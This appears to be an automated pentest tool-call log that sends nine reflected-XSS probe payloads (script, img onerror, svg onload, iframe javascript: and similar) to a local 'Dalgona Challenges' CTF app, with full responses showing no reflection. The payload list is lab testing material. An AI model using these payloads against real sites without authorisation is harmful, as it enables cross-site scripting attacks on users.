# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: root_xss_param_reflect_test
- **Call ID**: 3ENxfiW4MnycSGDf39uBhn8P3Il

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32809
concurrent: 5
delay-seconds: 0
https: auto
keyword: alert
max-body-size: 4096
method: GET
paths: |-
    /
    /?q=<script>alert('XSS')</script>
    /?search=<img src=x onerror=alert('XSS')>
    /?id=javascript:alert('XSS')
    /?name=<svg/onload=alert('XSS')>
    /?input="><body onload=alert('XSS')>
    /?value='><details open ontoggle=alert('XSS')>
    /?xss=<iframe src=javascript:alert('XSS')>
    /?test=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 9
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/9] / -> Status: 200, Size: 1090 bytes
[info] [5/9] /?name=<svg/onload=alert('XSS')> -> Status: 200, Size: 1090 bytes
[info] [4/9] /?id=javascript:alert('XSS') -> Status: 200, Size: 1090 bytes
[info] [2/9] /?q=<script>alert('XSS')</script> -> Status: 200, Size: 1090 bytes
[info] [3/9] /?search=<img src=x onerror=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [6/9] /?input="><body onload=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [7/9] /?value='><details open ontoggle=alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [8/9] /?xss=<iframe src=javascript:alert('XSS')> -> Status: 0, Size: 0 bytes
[info] [9/9] /?test=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E -> Status: 200, Size: 1090 bytes
[info] === Batch Request Summary ===
[info] Total: 9, Success: 9, Filtered: 0, Errors: 0
[info] Request #3: Found keyword 'alert' in response
[info] Request #6: Found keyword 'alert' in response
[info] Request #7: Found keyword 'alert' in response
[info] Request #8: Found keyword 'alert' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-222299516.txt
[info] === Batch HTTP Request Results ===
Total Requests: 9
Successful: 9
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:35:34 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #5 ---
Path: /?name=<svg/onload=alert('XSS')>
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:35:34 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #4 ---
Path: /?id=javascript:alert('XSS')
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:35:34 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #2 ---
Path: /?q=<script>alert('XSS')</script>
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:35:34 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>


--- Request #3 ---
Path: /?search=<img src=x onerror=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /?search=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?search=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
                                                                            ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #6 ---
Path: /?input="><body onload=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ('GET /?input="&gt;&lt;body onload=alert(\'XSS\')&gt; HTTP/1.1').
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ('GET /?input="&gt;&lt;body onload=alert(\'XSS\')&gt; HTTP/1.1').
                                                                          ^~~~~~                        
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #7 ---
Path: /?value='><details open ontoggle=alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /?value='&gt;&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?value='&gt;&lt;details open ontoggle=alert('XSS')&gt; HTTP/1.1").
                                                                                    ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #8 ---
Path: /?xss=<iframe src=javascript:alert('XSS')>
Status: 0
Size: 0 bytes
HTTPS: false
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /?xss=&lt;iframe src=javascript:alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>



Keyword Match [alert]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
   7 > <p>Message: Bad request syntax ("GET /?xss=&lt;iframe src=javascript:alert('XSS')&gt; HTTP/1.1").
                                                                             ^~~~~~                      
   8 | <p>Error code explanation: 400 = Bad request syntax or unsupported method.
   9 | </body>
  10 | 


--- Request #9 ---
Path: /?test=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E
Status: 200
Size: 1090 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 29 May 2026 05:35:34 GMT
Content-Length: 1090


    	<html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/index.css">
            <title>Dalgona Challenges</title>
        </head>

	        <article class="widget widget__login">
	        <div class="widget__content">
	    		<div class="box">
	                <form class="box-form">
	                    <img class="text-img" src="static/img/logo5_white.png">
				        <h1>Dalgona Challenges</h1>
	                    <div class="init-table">
                            <div class="row">
                                <div class="column"><a class="text" type=text href="page"><img src="static/img/cookies/new_star.png" alt="Star" width="150" height="150">Page</a></div>
				            </div>
                        </br>
				        </div>
				        </br>
				        </br>
				        <p></p>
	                </form>
	                </br>
				</div>
	        </div>
	    </html>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /                                                  200      1090      
[info] 5      /?name=<svg/onload=alert('XSS')>                   200      1090      
[info] 4      /?id=javascript:alert('XSS')                       200      1090      
[info] 2      /?q=<script>alert('XSS')</script>                  200      1090      
[info] 3      /?search=<img src=x onerror=alert('XSS')>          0        0         
[info] 6      /?input="><body onload=alert('XSS')>               0        0         
[info] 7      /?value='><details open ontoggle=alert('XSS')>     0        0         
[info] 8      /?xss=<iframe src=javascript:alert('XSS')>         0        0         
[info] 9      /?test=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E   200      1090      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
